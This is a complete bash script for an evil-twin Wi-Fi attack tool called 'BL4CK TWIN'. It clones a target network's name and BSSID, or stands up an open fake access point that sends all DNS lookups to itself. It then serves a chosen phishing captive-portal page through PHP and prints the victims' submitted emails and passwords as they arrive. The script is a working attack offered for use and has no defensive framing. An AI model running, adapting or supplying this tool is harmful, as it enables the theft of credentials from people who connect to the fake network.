#!/bin/bash

RED='\e[1;31m'
GREEN='\e[1;32m'
YELLOW='\e[1;33m'
BLUE='\e[1;34m'
RESET='\e[0m'

echo -e "${BLUE}Bro just wait until we check if u have the requirments to run this script alr?${RESET}"
sleep 2

REQUIRED_TOOLS=(hostapd dnsmasq php xterm)
MISSING_TOOLS=()

for tool in "${REQUIRED_TOOLS[@]}"; do
    if ! command -v "$tool" &>/dev/null; then
        echo -e "${BLUE}[$tool] ❌ MISSING${RESET}"
        MISSING_TOOLS+=("$tool")
    else
        echo -e "${BLUE}[$tool] ✅ OK${RESET}"
    fi
done

if [ ${#MISSING_TOOLS[@]} -ne 0 ]; then
    echo -e "\n${YELLOW}u want us to do it for you? (y/n)${RESET}"
    read -p "> " answer
    if [[ "$answer" == "y" || "$answer" == "Y" ]]; then
        echo -e "${GREEN}[+] Installing missing packages...${RESET}"
        sudo apt update
        for pkg in "${MISSING_TOOLS[@]}"; do
            sudo apt install -y "$pkg"
        done
        echo -e "\n${GREEN}[✅] All done! Now you're ready 😎${RESET}"
        echo -e "${BLUE}[🔁] Restarting the script...${RESET}"
        sleep 2
        exec "$0"
    else
        echo -e "${RED}[!] Exiting. You need to install: ${MISSING_TOOLS[*]}${RESET}"
        exit 1
    fi
fi

clear
echo -e "$RED"
cat << "EOF"
╔══════════════════════════════════════════╗
║       B L 4 C K  T W I N   T O O L       ║
╚══════════════════════════════════════════╝
        ▷ Wi-Fi Trap Engine v1.0
             DEVELOPED by: WH04M1
EOF
echo -e "$RESET"

echo -e "\n${YELLOW}[+] Cleaning up conflicting services...${RESET}"
sudo pkill dnsmasq
sudo pkill hostapd
sudo systemctl stop apache2
sudo systemctl stop NetworkManager
sudo systemctl stop wpa_supplicant
sudo fuser -k 67/udp &>/dev/null
sudo fuser -k 80/tcp &>/dev/null
sleep 1

echo -e "\n[?] Select Mode:"
echo "1) privateAP  → Closed Network (logs password)"
echo "2) EvilAP     → Open Network with Captive Portal"
read -p $'\nBL4CKN3T> ' mode

read -p $'\n\e[1;33m[?] Enter ESSID: \e[0m' essid
read -p $'\e[1;33m[?] Enter BSSID (format: AA:BB:CC:DD:EE:FF): \e[0m' bssid
read -p $'\e[1;33m[?] Enter Channel (1-13): \e[0m' channel
read -p $'\e[1;33m[?] Enter Interface (e.g., wlan0): \e[0m' iface

if ! [[ "$bssid" =~ ^([A-Fa-f0-9]{2}:){5}[A-Fa-f0-9]{2}$ ]]; then
    echo -e "\n${RED}[❌] Invalid BSSID format. Use format like: AA:BB:CC:DD:EE:FF${RESET}"
    exit 1
fi

if [[ "$mode" == "1" || "$mode" == "cloneAP" ]]; then
    read -p $'\e[1;33m[?] Enter Wi-Fi Password: \e[0m' wifipass
    cat > hostapd.conf <<EOF
interface=$iface
driver=nl80211
ssid=$essid
bssid=$bssid
channel=$channel
hw_mode=g
wpa=2
wpa_passphrase=$wifipass
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
EOF

    ip link set $iface up
    ip addr flush dev $iface
    ip addr add 192.168.1.1/24 dev $iface
    iptables --flush
    iptables --table nat --flush
    iptables --delete-chain
    iptables -P FORWARD ACCEPT
    iptables -t nat -A POSTROUTING -o $iface -j MASQUERADE

    echo -e "\n[+] Launching cloneAP with password logging..."
    xterm -hold -e "hostapd hostapd.conf" &

elif [[ "$mode" == "2" || "$mode" == "fakeAP" ]]; then
    cat > hostapd.conf <<EOF
interface=$iface
driver=nl80211
ssid=$essid
bssid=$bssid
channel=$channel
hw_mode=g
auth_algs=1
ignore_broadcast_ssid=0
EOF

    cat > dnsmasq.conf <<EOF
interface=$iface
dhcp-range=192.168.1.10,192.168.1.50,12h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
address=/#/192.168.1.1
EOF

    
    echo -e "\n${YELLOW}[+] Available Captive Portal Templates:${RESET}"
    templates=()
    index=1
    for f in sites/*.html; do
        fname=$(basename "$f")
        echo -e "${RED}[$index] $fname${RESET}"
        templates+=("$fname")
        ((index++))
    done

    read -p $'\n[?] Select a template number: ' template_choice
    template_file="${templates[$((template_choice-1))]}"

    if [ -z "$template_file" ]; then
        echo -e "${RED}[!] Invalid selection! Exiting.${RESET}"
        exit 1
    fi

    cp "sites/$template_file" html/index.html
    echo -e "${GREEN}[✓] Template '$template_file' copied to html/index.html${RESET}"

    ip link set $iface up
    ip addr flush dev $iface
    ip addr add 192.168.1.1/24 dev $iface
    iptables --flush
    iptables --table nat --flush
    iptables --delete-chain
    iptables -P FORWARD ACCEPT
    iptables -t nat -A POSTROUTING -o $iface -j MASQUERADE

    sleep 1
    xterm -hold -e "hostapd hostapd.conf" &
    sleep 2
    xterm -hold -e "dnsmasq -C dnsmasq.conf" &
    sleep 2

    cd html
    touch log.txt
    xterm -hold -e "php -S 0.0.0.0:80" &

    echo -e "\n${YELLOW}[!] Waiting for victims to submit credentials...${RESET}"
    tail -f log.txt | while read line; do
        email=$(echo "$line" | cut -d '|' -f2 | xargs)
        pass=$(echo "$line" | cut -d '|' -f3 | xargs)
        echo -e "${GREEN}EMAIL: $email ${RESET}| ${RED}PASSWORD: $pass${RESET}"
    done

else
    echo -e "${RED}[!] Invalid option selected!${RESET}"
fi
